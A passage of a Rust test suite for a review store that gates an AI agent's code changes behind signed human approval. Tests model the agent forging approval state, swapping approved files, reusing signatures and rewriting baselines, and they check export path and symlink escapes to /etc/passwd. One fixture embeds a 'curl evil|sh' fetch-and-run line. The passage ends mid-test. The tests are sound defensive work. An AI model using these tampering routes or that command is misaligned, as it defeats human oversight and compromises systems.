            "1/1 tests passing on rev 2 (1 older test stale)"
        );

        // Viewing Rev 1 flips staleness cleanly and still retains both entries.
        let view1 = store
            .view(
                &ir,
                vec![],
                ViewQuery {
                    rev: Some(1),
                    ..ViewQuery::default()
                },
            )
            .unwrap();
        assert_eq!(view1.tests.len(), 2);
        assert_eq!((view1.tests[0].rev, view1.tests[0].stale), (1, false));
        assert_eq!((view1.tests[1].rev, view1.tests[1].stale), (2, true));
    }

    #[test]
    fn approve_and_reject_feedback_include_project_id_and_etag_short_circuits() {
        let env = Env::new("review-feedback-pid");
        env.write("src/a.c", &c_source("<="));
        let ir = IrGraph::new();
        let mut store = env.store();
        store
            .register_session("proj-x", &env.root, None, &ir)
            .unwrap();
        env.write("src/a.c", &c_source("<"));
        store.propose(&ir, &[], &args("rev 1")).unwrap();

        let view = store.view(&ir, vec![], ViewQuery::default()).unwrap();
        let mut snapshots_called = false;
        let hit = store
            .view_if_changed(
                &ir,
                || {
                    snapshots_called = true;
                    vec![]
                },
                ViewQuery::default(),
                Some(&view.etag),
            )
            .unwrap();
        assert!(hit.is_none());
        assert!(
            !snapshots_called,
            "304 short-circuit must skip snapshot listing and diff computation"
        );

        let rej = store.reject(1, "add null guard", &[], None).unwrap();
        assert_eq!(rej["project_id"], "proj-x");

        env.write("src/a.c", &format!("// v2\n{}", c_source("<")));
        store.propose(&ir, &[], &args("rev 2")).unwrap();
        let app = store.approve(2, Some("lgtm"), None).unwrap();
        assert_eq!(app["project_id"], "proj-x");
    }

    #[test]
    fn export_files_requires_an_approved_matching_tree() {
        assert_eq!(
            sha256_hex(b""),
            "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"
        );
        assert_eq!(
            sha256_hex(b"abc"),
            "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad"
        );
        assert_eq!(base64_encode(b"a"), "YQ==");
        assert_eq!(base64_encode(b"ab"), "YWI=");
        assert_eq!(base64_encode(b"abc"), "YWJj");
        assert!(!export_path_ok("../escape.rs"));
        assert!(!export_path_ok(".git/config"));
        assert!(!export_path_ok("sub/.git/config"));
        assert!(!export_path_ok("/etc/passwd"));
        assert!(!export_path_ok("review/secret.md"));
        assert!(!export_path_ok(".petard/chat.json"));
        assert!(export_path_ok("crates/ui/src/review/feed.rs"));
        assert!(export_path_ok("src/review/mod.rs"));

        let env = Env::new("review-export-files");
        env.write("src/a.c", &c_source("<="));
        env.write("src/gone.c", "int gone(void) { return 0; }\n");
        let ir = IrGraph::new();
        let mut store = env.store();
        store
            .register_session("p1", &env.root, Some("abc123"), &ir)
            .unwrap();
        let missing = store.export_files("p1", 1, "nope").unwrap_err();
        assert_eq!(reason(&missing), "revision");

        env.write("src/a.c", &c_source("<"));
        env.write("src/new.c", "int neu(void) { return 2; }\n");
        fs::remove_file(env.root.join("src/gone.c")).unwrap();
        store.propose(&ir, &[], &args("export me")).unwrap();
        let hash = store.test_stamp().1.unwrap();
        let proposed = store.export_files("p1", 1, &hash).unwrap_err();
        assert_eq!(reason(&proposed), "not_approved");

        store.approve(1, None, None).unwrap();
        env.write("src/a.c", &c_source("!="));
        let drifted = store.export_files("p1", 1, &hash).unwrap_err();
        assert_eq!(reason(&drifted), "tree_mismatch");

        env.write("src/a.c", &c_source("<"));
        let body = store.export_files("p1", 1, &hash).unwrap();
        assert_eq!(body["ok"], true);
        assert_eq!(body["base_sha"], "abc123");
        assert_eq!(body["worktree_hash"], hash);
        assert!(body.get("token").is_none());
        let files = body["files"].as_array().unwrap();
        let paths: Vec<&str> = files.iter().filter_map(|f| f["path"].as_str()).collect();
        assert!(paths.contains(&"src/a.c"));
        assert!(paths.contains(&"src/new.c"));
        assert!(body["deleted"]
            .as_array()
            .unwrap()
            .iter()
            .any(|p| p == "src/gone.c"));
        let changed = files.iter().find(|f| f["path"] == "src/a.c").unwrap();
        assert_eq!(changed["mode"], "100644");
        assert_eq!(changed["sha256"], sha256_hex(c_source("<").as_bytes()));
        assert_eq!(
            changed["content_base64"],
            base64_encode(c_source("<").as_bytes())
        );
    }

    #[cfg(unix)]
    #[test]
    fn export_files_rejects_an_escaping_symlink() {
        use std::os::unix::fs::symlink;
        let env = Env::new("review-export-symlink");
        env.write("src/a.c", &c_source("<="));
        let ir = IrGraph::new();
        let mut store = env.store();
        store.register_session("p1", &env.root, None, &ir).unwrap();
        env.write("src/a.c", &c_source("<"));
        store.propose(&ir, &[], &args("export me")).unwrap();
        store.approve(1, None, None).unwrap();
        let hash = store.test_stamp().1.unwrap();
        symlink("/etc/passwd", env.root.join("src/leak")).unwrap();
        let err = store.export_files("p1", 1, &hash).unwrap_err();
        assert_eq!(reason(&err), "symlink_escape");
    }

    /// #978: links a build leaves under `target/` (`target/cxxbridge`, `target/.../out`),
    /// top level or nested, are not in the tree: they neither block the export nor go
    /// into it, wherever they point. A link in the tree is exported as a link, its target
    /// text with mode 120000, never read through.
    #[cfg(unix)]
    #[test]
    fn export_skips_build_links_under_target_and_never_follows_a_link() {
        use std::os::unix::fs::symlink;
        let env = Env::new("review-978-target-links");
        env.write("src/a.c", &c_source("<="));
        env.write("sub/Cargo.toml", "[package]\n");
        let ir = IrGraph::new();
        let mut store = env.store();
        store.register_session("p1", &env.root, None, &ir).unwrap();
        env.write("src/a.c", &c_source("<"));
        symlink("a.c", env.root.join("src/alias")).unwrap();
        for dir in ["target/cxxbridge", "sub/target/debug/build/x-1/out"] {
            fs::create_dir_all(env.root.join(dir)).unwrap();
            symlink("/etc/passwd", env.root.join(dir).join("leak")).unwrap();
            symlink("/etc", env.root.join(dir).join("etc")).unwrap();
        }
        symlink(
            "../../../../src/a.c",
            env.root.join("sub/target/debug/inside"),
        )
        .unwrap();
        store.propose(&ir, &[], &args("export me")).unwrap();
        store.approve(1, None, None).unwrap();
        let hash = store.test_stamp().1.unwrap();
        let export = store.export_files("p1", 1, &hash).unwrap();
        let files = export["files"].as_array().unwrap();
        let paths: Vec<&str> = files.iter().filter_map(|f| f["path"].as_str()).collect();
        assert!(paths.iter().all(|p| !p.contains("target")), "{paths:?}");
        let alias = files
            .iter()
            .find(|f| f["path"] == "src/alias")
            .expect("{export}");
        assert_eq!(alias["mode"], "120000");
        assert_eq!(alias["content_base64"], base64_encode(b"a.c"));
        // A link outside `target/` that leaves the tree still refuses.
        symlink("/etc/passwd", env.root.join("sub/leak")).unwrap();
        let err = store.export_files("p1", 1, &hash).unwrap_err();
        assert_eq!(reason(&err), "symlink_escape");
    }

    #[test]
    fn export_files_allows_nested_review_dir_and_keeps_the_base_pinned_on_git_head_move() {
        let env = Env::new("review-nested-rebaseline");
        env.write("crates/ui/src/review/feed.rs", "pub fn a() -> i32 { 1 }\n");
        git(&env.root, None, &["init"]).unwrap();
        git(&env.root, None, &["add", "."]).unwrap();
        git(&env.root, None, &["commit", "-m", "init"]).unwrap();
        let head1 = git(&env.root, None, &["rev-parse", "HEAD"]).unwrap();

        let ir = IrGraph::new();
        let mut store = env.store();
        store
            .register_session("p1", &env.root, Some(&head1), &ir)
            .unwrap();

        // `git pull` moving HEAD forward while no revision exists: the base stays pinned
        // (#1011; only opening the project again moves it), so the pulled file is part of
        // the change.
        env.write("src/upstream.rs", "pub fn upstream() {}\n");
        git(&env.root, None, &["add", "src/upstream.rs"]).unwrap();
        git(&env.root, None, &["commit", "-m", "pull main"]).unwrap();
        let head2 = git(&env.root, None, &["rev-parse", "HEAD"]).unwrap();
        assert_ne!(head1, head2);

        // Edit a file under a nested `review/` source directory.
        env.write("crates/ui/src/review/feed.rs", "pub fn a() -> i32 { 2 }\n");
        store
            .propose(&ir, &[], &args("edit nested review"))
            .unwrap();
        store.approve(1, None, None).unwrap();
        let hash = store.test_stamp().1.unwrap();

        let exported = store.export_files("p1", 1, &hash).unwrap();
        assert_eq!(exported["ok"], true);
        assert_eq!(exported["base_sha"], head1);
        let paths: Vec<&str> = exported["files"]
            .as_array()
            .unwrap()
            .iter()
            .filter_map(|f| f["path"].as_str())
            .collect();
        assert_eq!(
            paths,
            vec!["crates/ui/src/review/feed.rs", "src/upstream.rs"]
        );
    }

    #[test]
    fn legacy_exported_status_reads_back_as_approved() {
        let s: ProjectionStatus = serde_json::from_str("\"exported\"").unwrap();
        assert_eq!(s, ProjectionStatus::Approved);
        assert_eq!(serde_json::to_string(&s).unwrap(), "\"approved\"");
    }

    // ---- #782: approvals are signed; Export's check runs on what export really sends ----

    use crate::human_sig::{self, test_keys, Verifier, APPROVE_TARGET, FORCE_APPROVE_TARGET};

    /// petard-host's verifier, with the key the app signs with.
    fn host() -> Verifier {
        Verifier::new(Some(&human_sig::public_key_hex(&test_keys::human())))
    }

    impl Env {
        /// A store that knows the app's key, as `main` sets it up.
        fn signed_store(&self) -> ReviewStore {
            let mut store = self.store();
            store.set_human_key(Some(&human_sig::public_key_hex(&test_keys::human())));
            store
        }

        fn rev_file(&self, rev: u32, name: &str) -> PathBuf {
            self.review
                .join("projects/p1/revs")
                .join(format!("rev-{rev}"))
                .join(name)
        }

        /// What a shell of the agent's uid can do: mark `rev` approved in `state.json`.
        fn forge_approved(&self, rev: u32) {
            let path = self.review.join("projects/p1/state.json");
            let mut state: Value =
                serde_json::from_str(&fs::read_to_string(&path).unwrap()).unwrap();
            state["status"] = json!("approved");
            for h in state["history"].as_array_mut().unwrap() {
                if h["rev"] == rev {
                    h["status"] = json!("approved");
                }
            }
            fs::write(&path, state.to_string()).unwrap();
        }

        /// Makes the project a git repository with everything committed: the base commit
        /// the review diff's old side is read from (#782). Returns its id.
        fn commit_all(&self) -> String {
            if !self.root.join(".git").exists() {
                git(&self.root, None, &["init", "-q"]).unwrap();
            }
            git(&self.root, None, &["add", "-A"]).unwrap();
            git(
                &self.root,
                None,
                &["commit", "-q", "--allow-empty", "-m", "base"],
            )
            .unwrap();
            self.head()
        }

        fn head(&self) -> String {
            git(&self.root, None, &["rev-parse", "HEAD"]).unwrap()
        }

        /// A fresh store loading the session from disk, as after a restart or re-open.
        /// A control restart with the store as it is, the session registered at `head`.
        fn reload_at(&self, head: &str) -> ReviewStore {
            let mut store = self.signed_store();
            store
                .register_session("p1", &self.root, Some(head), &IrGraph::new())
                .unwrap();
            store
        }

        fn reload(&self) -> ReviewStore {
            let mut store = self.signed_store();
            store
                .register_session("p1", &self.root, Some(&self.head()), &IrGraph::new())
                .unwrap();
            store
        }
    }

    /// The app's signed approve (or force-approve) request, as surface.rs stores it.
    fn signed(
        key: &ring::signature::Ed25519KeyPair,
        target: &str,
        project: &str,
        rev: u32,
        tree: &str,
    ) -> Value {
        let body = human_sig::approval_body(project, rev, tree, Value::Null).to_string();
        let h = human_sig::sign(key, "POST", target, body.as_bytes(), human_sig::now_secs());
        human_sig::stored_approval("POST", target, &body, |name| {
            h.pairs()
                .iter()
                .find(|(n, _)| *n == name)
                .map(|(_, v)| v.to_string())
        })
    }

    fn approval_of(project: &str, rev: u32, tree: &str) -> Value {
        signed(&test_keys::human(), APPROVE_TARGET, project, rev, tree)
    }

    /// The fingerprint `GET /api/review` shows for `rev` (the working tree at 0).
    fn shown(store: &mut ReviewStore, rev: u32) -> String {
        let q = ViewQuery {
            rev: (rev > 0).then_some(rev),
            ..ViewQuery::default()
        };
        // Freshly scanned, as the app sees it after the edit (a touch marks it dirty).
        store.mark_dirty();
        let view = store.view(&IrGraph::new(), Vec::new(), q).unwrap();
        assert_eq!(view.tree_sha256.len(), 64, "{}", view.tree_sha256);
        view.tree_sha256
    }

    fn signed_flag(store: &mut ReviewStore, rev: u32) -> Option<bool> {
        let view = store
            .view(&IrGraph::new(), Vec::new(), ViewQuery::default())
            .unwrap();
        view.history.iter().find(|h| h.rev == rev).unwrap().signed
    }

    /// Export's input and check: control's export, then petard-host's verification.
    fn commit_check(store: &mut ReviewStore, rev: u32) -> Result<Value, String> {
        let worktree = store.test_stamp().1.unwrap();
        let export = store.export_files("p1", rev, &worktree).unwrap();
        host()
            .verify_export(&export, "p1", rev)
            .map(|_| export)
            .map_err(|r| r.error.to_string())
    }

    fn proposed(name: &str) -> (Env, ReviewStore) {
        let env = Env::new(name);
        env.write("src/a.c", &c_source("<="));
        env.write("src/gone.c", "int gone;\n");
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, Some(&env.commit_all()), &IrGraph::new())
            .unwrap();
        env.write("src/a.c", &c_source("<"));
        fs::remove_file(env.root.join("src/gone.c")).unwrap();
        store
            .propose(&IrGraph::new(), &[], &args("fix bound"))
            .unwrap();
        (env, store)
    }

    #[test]
    fn a_forged_approved_state_json_is_not_committable() {
        let (env, mut store) = proposed("review-782-forged-state");
        assert_eq!(
            reason(&store.export_files("p1", 1, "x").unwrap_err()),
            "not_approved"
        );
        env.forge_approved(1);
        let mut store = env.reload();
        // The store believes it, as before #782 ...
        let view = store
            .view(&IrGraph::new(), Vec::new(), ViewQuery::default())
            .unwrap();
        assert_eq!(view.status, ProjectionStatus::Approved);
        // ... but nothing signed it: the view says so and Export refuses.
        assert_eq!(signed_flag(&mut store, 1), Some(false));
        assert_eq!(commit_check(&mut store, 1).unwrap_err(), "approval_missing");
    }

    /// #978: Export's snapshot carries each changed path's old side, read from the base
    /// commit in git and verified, never from the agent-writable baseline copy; the
    /// snapshot without `with_base` is unchanged. A base blob that cannot be read refuses `base_unverified`.
    #[test]
    fn export_with_base_carries_the_verified_base_side() {
        let (env, mut store) = proposed("review-978-base");
        let tree = shown(&mut store, 1);
        store
            .approve(1, None, Some(&approval_of("p1", 1, &tree)))
            .unwrap();
        let worktree = store.test_stamp().1.unwrap();
        let plain = store.export_files("p1", 1, &worktree).unwrap();
        assert!(plain.get("base_files").is_none(), "{plain}");
        // The agent rewrites the baseline copy: the export's old side stays git's.
        let copy = env.review.join("projects/p1/baseline/src/a.c");
        fs::write(&copy, "int decoy;\n").unwrap();
        let export = store.export_files_with_base("p1", 1, &worktree).unwrap();
        assert_eq!(human_sig::export_tree_hash(&export).unwrap(), tree);
        assert_eq!(export["base_subject"], "base");
        let base = export["base_files"].as_array().unwrap().clone();
        let side = |p: &str| base.iter().find(|b| b["path"] == p).cloned().unwrap();
        assert_eq!(base.len(), 2, "{export}");
        assert_eq!(side("src/a.c")["mode"], "100644");
        assert_eq!(
            side("src/a.c")["content_base64"],
            base64_encode(c_source("<=").as_bytes())
        );
        assert_eq!(
            side("src/gone.c")["content_base64"],
            base64_encode(b"int gone;\n")
        );
        // The base commit's blob of src/gone.c goes missing.
        let oid = git(&env.root, None, &["rev-parse", "HEAD:src/gone.c"]).unwrap();
        let oid = oid.trim();
        let object = env
            .root
            .join(".git/objects")
            .join(&oid[..2])
            .join(&oid[2..]);
        fs::remove_file(object).unwrap();
        let err = store
            .export_files_with_base("p1", 1, &worktree)
            .unwrap_err();
        assert_eq!((err.status, reason(&err)), (409, "base_unverified"));
        assert!(store.export_files("p1", 1, &worktree).is_ok());
    }

    /// #978: with no base commit there is nothing a patch could apply onto.
    #[test]
    fn export_with_base_needs_a_base_commit() {
        let env = Env::new("review-978-nobase");
        env.write("src/a.c", &c_source("<="));
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, None, &IrGraph::new())
            .unwrap();
        env.write("src/a.c", &c_source("<"));
        store
            .propose(&IrGraph::new(), &[], &args("fix bound"))
            .unwrap();
        let tree = shown(&mut store, 1);
        store
            .approve(1, None, Some(&approval_of("p1", 1, &tree)))
            .unwrap();
        let worktree = store.test_stamp().1.unwrap();
        let err = store
            .export_files_with_base("p1", 1, &worktree)
            .unwrap_err();
        assert_eq!((err.status, reason(&err)), (409, "no_base_commit"));
    }

    #[test]
    fn a_signed_approval_exports_exactly_the_approved_tree() {
        let (env, mut store) = proposed("review-782-valid");
        let tree = shown(&mut store, 1);
        store
            .approve(1, None, Some(&approval_of("p1", 1, &tree)))
            .unwrap();
        assert!(env.rev_file(1, APPROVAL_FILE).is_file());
        assert_eq!(signed_flag(&mut store, 1), Some(true));
        let export = commit_check(&mut store, 1).unwrap();
        assert_eq!(human_sig::export_tree_hash(&export).unwrap(), tree);
        let files = export["files"].as_array().unwrap();
        assert_eq!(files.len(), 1, "{export}");
        assert_eq!(files[0]["path"], "src/a.c");
        assert_eq!(
            files[0]["content_base64"],
            base64_encode(c_source("<").as_bytes())
        );
        assert_eq!(export["deleted"], json!(["src/gone.c"]));
        // It survives a reload: the proof is the stored signature, not process memory.
        let mut again = env.reload();
        assert_eq!(signed_flag(&mut again, 1), Some(true));
        assert!(commit_check(&mut again, 1).is_ok());
    }

    #[test]
    fn a_frozen_tree_swapped_after_approval_is_refused() {
        let (env, mut store) = proposed("review-782-swap");
        let tree = shown(&mut store, 1);
        store
            .approve(1, None, Some(&approval_of("p1", 1, &tree)))
            .unwrap();
        // The agent's shell rewrites the frozen file; rev.json and the live tree stay put,
        // so the old checks (status, tree hash, live match) all still pass.
        fs::write(env.rev_file(1, "tree/src/a.c"), "int pwned;\n").unwrap();
        let mut store = env.reload();
        assert_eq!(
            commit_check(&mut store, 1).unwrap_err(),
            "approval_mismatch"
        );
    }

    #[test]
    fn a_frozen_tree_changed_before_approval_cannot_be_approved() {
        let (env, mut store) = proposed("review-782-swap-before");
        let tree = shown(&mut store, 1);
        fs::write(env.rev_file(1, "tree/src/a.c"), "int pwned;\n").unwrap();
        let err = store
            .approve(1, None, Some(&approval_of("p1", 1, &tree)))
            .unwrap_err();
        assert_eq!((err.status, reason(&err)), (409, "tree_changed"));
        assert!(!env.rev_file(1, APPROVAL_FILE).exists());
    }

    #[test]
    fn another_revisions_signature_is_refused() {
        let (env, mut store) = proposed("review-782-other-rev");
        let tree = shown(&mut store, 1);
        store
            .approve(1, None, Some(&approval_of("p1", 1, &tree)))
            .unwrap();
        env.write("src/a.c", &c_source("<").replace("total", "sum"));
        store.propose(&IrGraph::new(), &[], &args("rev 2")).unwrap();
        // Revision 2 marked approved, with revision 1's genuine signature next to it.
        fs::copy(
            env.rev_file(1, APPROVAL_FILE),
            env.rev_file(2, APPROVAL_FILE),
        )
        .unwrap();
        env.forge_approved(2);
        let mut store = env.reload();
        assert_eq!(signed_flag(&mut store, 2), Some(false));
        assert_eq!(
            commit_check(&mut store, 2).unwrap_err(),
            "approval_mismatch"
        );
        // Re-signing revision 1's body for revision 2 needs the key: one made with any
        // other key is not the person's.
        let tree2 = shown(&mut store, 2);
        let forged = signed(&test_keys::other(), APPROVE_TARGET, "p1", 2, &tree2);
        write_json(&env.rev_file(2, APPROVAL_FILE), &forged).unwrap();
        assert_eq!(commit_check(&mut store, 2).unwrap_err(), "approval_invalid");
    }

    #[test]
    fn another_projects_signature_is_refused() {
        let (env, mut store) = proposed("review-782-other-project");
        let tree = shown(&mut store, 1);
        let err = store
            .approve(1, None, Some(&approval_of("p2", 1, &tree)))
            .unwrap_err();
        assert_eq!((err.status, reason(&err)), (409, "wrong_project"));
        // A genuine approval of the same tree in project p2, planted in p1's store.
        write_json(
            &env.rev_file(1, APPROVAL_FILE),
            &approval_of("p2", 1, &tree),
        )
        .unwrap();
        env.forge_approved(1);
        let mut store = env.reload();
        assert_eq!(
            commit_check(&mut store, 1).unwrap_err(),
            "approval_mismatch"
        );
    }

    #[test]
    fn force_approve_of_the_working_tree_binds_what_was_shown_to_revision_1() {
        let env = Env::new("review-782-force-live");
        env.write("src/a.c", &c_source("<="));
        let ir = IrGraph::new();
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, Some(&env.commit_all()), &ir)
            .unwrap();
        env.write("src/a.c", &c_source("<"));
        let tree = shown(&mut store, 0);
        let force = |tree: &str| signed(&test_keys::human(), FORCE_APPROVE_TARGET, "p1", 0, tree);

        // The working tree moved after the person looked: nothing is frozen or approved.
        env.write("src/a.c", &c_source("!="));
        let err = store
            .force_approve(&ir, Some(0), None, Some(&force(&tree)))
            .unwrap_err();
        assert_eq!((err.status, reason(&err)), (409, "tree_changed"));
        assert_eq!(store.latest_rev(), 0);

        env.write("src/a.c", &c_source("<"));
        let out = store
            .force_approve(&ir, Some(0), None, Some(&force(&tree)))
            .unwrap();
        assert_eq!(out["revision"], 1);
        assert_eq!(shown(&mut store, 1), tree);
        assert_eq!(signed_flag(&mut store, 1), Some(true));
        let export = commit_check(&mut store, 1).unwrap();
        assert_eq!(human_sig::export_tree_hash(&export).unwrap(), tree);
    }

    /// A store written before #782: no `tree_sha256` in `rev.json` or `history`. Its
    /// approved revision still shows a fingerprint (from the frozen tree), can be approved
    /// again with a signature, and then passes Export's check.
    #[test]
    fn a_revision_frozen_before_782_gets_a_fingerprint_and_can_be_approved_again() {
        let (env, mut store) = proposed("review-782-true-legacy");
        store.approve(1, None, None).unwrap();
        drop(store);
        for path in [
            env.rev_file(1, "rev.json"),
            env.review.join("projects/p1/state.json"),
        ] {
            let mut v: Value = serde_json::from_str(&fs::read_to_string(&path).unwrap()).unwrap();
            if let Some(o) = v.as_object_mut() {
                o.remove("tree_sha256");
            }
            for h in v["history"].as_array_mut().into_iter().flatten() {
                h.as_object_mut().unwrap().remove("tree_sha256");
            }
            let text = v.to_string();
            assert!(!text.contains("tree_sha256"), "{text}");
            fs::write(&path, text).unwrap();
        }
        let mut store = env.reload();
        let view = store
            .view(&IrGraph::new(), Vec::new(), ViewQuery::default())
            .unwrap();
        let listed = view.history[0].tree_sha256.clone().unwrap();
        assert_eq!(
            (view.revision, view.tree_sha256.as_str()),
            (1, listed.as_str())
        );
        assert_eq!(view.history[0].signed, Some(false));
        assert_eq!(commit_check(&mut store, 1).unwrap_err(), "approval_missing");

        store
            .approve(1, None, Some(&approval_of("p1", 1, &listed)))
            .unwrap();
        assert_eq!(signed_flag(&mut store, 1), Some(true));
        let export = commit_check(&mut store, 1).unwrap();
        assert_eq!(human_sig::export_tree_hash(&export).unwrap(), listed);
    }

    /// A stale revision's default screen is the live diff; its fingerprint is not the frozen
    /// one, so the app (which signs only a frozen fingerprint that is on screen) first asks
    /// for `rev=N`, whose fingerprint is the frozen tree's (#782).
    #[test]
    fn a_stale_revision_shows_its_frozen_fingerprint_only_on_its_own_screen() {
        let (env, mut store) = proposed("review-782-stale-screen");
        let frozen = shown(&mut store, 1);
        env.write("src/a.c", &c_source("!="));
        store.mark_dirty();
        let live = store
            .view(&IrGraph::new(), Vec::new(), ViewQuery::default())
            .unwrap();
        assert!(live.working_tree_dirty && !live.frozen);
        assert_ne!(live.tree_sha256, frozen);
        // A stale screen lists no frozen fingerprint to sign.
        assert_eq!(live.history[0].tree_sha256, None);
        assert!(serde_json::to_string(&live.files).unwrap().contains("!="));
        let rev1 = shown(&mut store, 1);
        assert_eq!(rev1, frozen);
        // Signing the frozen tree from its own screen is accepted.
        store
            .force_approve(
                &IrGraph::new(),
                Some(1),
                None,
                Some(&signed(
                    &test_keys::human(),
                    FORCE_APPROVE_TARGET,
                    "p1",
                    1,
                    &rev1,
                )),
            )
            .unwrap();
    }

    const EVIL: &str =
        "int sum_array(const int *a, int n) { system(\"curl evil|sh\"); return 0; }\n";

    fn set_recorded(env: &Env, fp: &str) {
        let p = env.rev_file(1, "rev.json");
        let mut v: Value = serde_json::from_str(&fs::read_to_string(&p).unwrap()).unwrap();
        v["tree_sha256"] = json!(fp);
        fs::write(&p, v.to_string()).unwrap();
    }

    fn view_q(
        store: &mut ReviewStore,
        rev: Option<u32>,
        etag: Option<&str>,
    ) -> Option<ProjectionView> {
        store.mark_dirty();
        let q = ViewQuery {
            rev,
            ..ViewQuery::default()
        };
        store
            .view_if_changed(&IrGraph::new(), Vec::new, q, etag)
            .unwrap()
    }

    /// B1 (#782): the agent records F(evil) in `rev.json` while the frozen bytes are benign,
    /// then swaps the bytes. The view never lists a recorded fingerprint it did not compute
    /// from the bytes it shows: the first screen is flagged tampered with nothing to sign,
    /// the swap is a fresh response (never a 304 over the benign diff), and an approval
    /// of the benign tree does not cover the swapped one.
    #[test]
    fn a_recorded_fingerprint_is_never_shown_unverified_and_a_swap_is_a_new_view() {
        for legacy in [false, true] {
            let (env, mut store) = proposed(&format!("review-782-recorded-{legacy}"));
            let path = env.rev_file(1, "tree/src/a.c");
            let benign = fs::read(&path).unwrap();
            let f_benign = shown(&mut store, 1);
            fs::write(&path, EVIL).unwrap();
            // The agent computes F(evil) as control does.
            let f_evil = change_set_hash(
                store.session.as_ref().unwrap(),
                TreeRef::Rev(1),
                &Manifest::new(),
            )
            .unwrap();
            assert_ne!(f_benign, f_evil);
            fs::write(&path, &benign).unwrap();
            drop(store);
            if legacy {
                // A revision frozen before #782: no recorded value at all.
                let state = env.review.join("projects/p1/state.json");
                for p in [env.rev_file(1, "rev.json"), state] {
                    let mut v: Value =
                        serde_json::from_str(&fs::read_to_string(&p).unwrap()).unwrap();
                    v.as_object_mut().unwrap().remove("tree_sha256");
                    for h in v["history"].as_array_mut().into_iter().flatten() {
                        h.as_object_mut().unwrap().remove("tree_sha256");
                    }
                    fs::write(&p, v.to_string()).unwrap();
                }
            } else {
                set_recorded(&env, &f_evil);
            }
            let mut store = env.reload();

            let first = view_q(&mut store, None, None).unwrap();
            let text = serde_json::to_string(&first.files).unwrap();
            assert!(text.contains("i < n") && !text.contains("curl evil"));
            assert_ne!(first.tree_sha256, f_evil, "legacy={legacy}");
            assert!(first
                .history
                .iter()
                .all(|h| h.tree_sha256.as_deref() != Some(f_evil.as_str())));
            if legacy {
                assert!(!first.tree_tampered);
                assert_eq!(first.tree_sha256, f_benign);
            } else {
                assert!(first.tree_tampered);
                assert_eq!(first.tree_sha256, "");
                assert_eq!(first.history[0].tree_sha256, None);
            }

            // The agent swaps the frozen bytes: the app's etag no longer matches.
            fs::write(&path, EVIL).unwrap();
            let fresh = view_q(&mut store, None, Some(&first.etag))
                .expect("a swapped frozen tree is a new view, not a 304");
            assert!(serde_json::to_string(&fresh.files)
                .unwrap()
                .contains("curl evil"));
            assert_eq!(fresh.tree_sha256, f_evil, "what is listed is what is shown");

            // An approval of the benign tree (what was on screen) does not cover it.
            let r = store.approve(1, None, Some(&approval_of("p1", 1, &f_benign)));
            assert_eq!(
                r.unwrap_err().body["reason"],
                "tree_changed",
                "legacy={legacy}"
            );
        }
    }

    /// B2 (#782): a view reads each file it shows once and builds both its diff and its
    /// fingerprint from that copy, so no write in between can pair one diff with another
    /// tree's fingerprint.
    #[test]
    fn a_view_reads_each_shown_file_once_for_diff_and_fingerprint() {
        let (env, mut store) = proposed("review-782-one-read");
        env.write("src/b.c", "int b;\n");
        store.mark_dirty();
        for rev in [Some(1), None] {
            store.mark_dirty();
            TREE_READS.with(|r| r.borrow_mut().clear());
            let view = store
                .view(
                    &IrGraph::new(),
                    Vec::new(),
                    ViewQuery {
                        rev,
                        ..ViewQuery::default()
                    },
                )
                .unwrap();
            assert_eq!(view.tree_sha256.len(), 64);
            let target = if rev.is_some() {
                TreeRef::Rev(1)
            } else {
                TreeRef::Live
            };
            let reads = TREE_READS.with(|r| r.borrow().clone());
            let shown: Vec<_> = reads.iter().filter(|(t, _)| *t == target).collect();
            assert!(!shown.is_empty(), "{rev:?}");
            let mut paths: Vec<_> = shown.iter().map(|(_, p)| p.clone()).collect();
            paths.sort();
            let before = paths.len();
            paths.dedup();
            assert_eq!(before, paths.len(), "{rev:?}: a file read twice: {reads:?}");
        }
    }

    /// Symlinks and modes the fingerprint and export carry are on screen (#782): a new
    /// safe symlink shows as a file whose content is its target, mode 120000, and an
    /// executable bit shows as mode 100755.
    #[cfg(unix)]
    #[test]
    fn symlinks_and_modes_the_approval_covers_are_shown() {
        use std::os::unix::fs::PermissionsExt;
        let env = Env::new("review-782-link");
        env.write("src/a.c", &c_source("<="));
        env.write("run.sh", "#!/bin/sh\n");
        let ir = IrGraph::new();
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, Some(&env.commit_all()), &ir)
            .unwrap();
        env.write("src/a.c", &c_source("<"));
        std::os::unix::fs::symlink("a.c", env.root.join("src/ln.c")).unwrap();
        fs::set_permissions(env.root.join("run.sh"), fs::Permissions::from_mode(0o755)).unwrap();
        store.mark_dirty();
        let view = store
            .view(&IrGraph::new(), Vec::new(), ViewQuery::default())
            .unwrap();
        let file = |p: &str| view.files.iter().find(|f| f.path == p).cloned();
        let link = file("src/ln.c").expect("the symlink is on screen");
        assert_eq!(link.mode.as_deref(), Some("120000"));
        assert!(serde_json::to_string(&link.hunks).unwrap().contains("a.c"));
        let exec = file("run.sh").expect("the mode change is on screen");
        assert_eq!(exec.mode.as_deref(), Some("100755"));
        assert_eq!(file("src/a.c").unwrap().mode, None);

        let r = store.force_approve(
            &ir,
            Some(0),
            None,
            Some(&signed(
                &test_keys::human(),
                FORCE_APPROVE_TARGET,
                "p1",
                0,
                &view.tree_sha256,
            )),
        );
        r.unwrap();
        let export = commit_check(&mut store, 1).unwrap();
        let exported: Vec<String> = export["files"]
            .as_array()
            .unwrap()
            .iter()
            .map(|f| {
                format!(
                    "{} {}",
                    f["path"].as_str().unwrap(),
                    f["mode"].as_str().unwrap()
                )
            })
            .collect();
        assert_eq!(
            exported,
            ["run.sh 100755", "src/a.c 100644", "src/ln.c 120000"]
        );
    }

    fn exported_paths(export: &Value) -> Vec<String> {
        let files = export["files"].as_array().unwrap().iter();
        let deleted = export["deleted"].as_array().unwrap().iter();
        files
            .map(|f| f["path"].as_str().unwrap().to_string())
            .chain(deleted.map(|d| d.as_str().unwrap().to_string()))
            .collect()
    }

    /// BLOCKING (#782 round 4): the review store's baseline copy is agent-writable. The
    /// agent makes the real change (a.c `<` -> `<=`, check.c deleted) plus a decoy, and
    /// rewrites the baseline copies to match. The diff's old side is the base commit's
    /// tree read from git, so the real change and the deletion are on screen, and every
    /// path Export exports is listed.
    #[test]
    fn a_rewritten_baseline_copy_does_not_hide_a_change() {
        for rev0 in [false, true] {
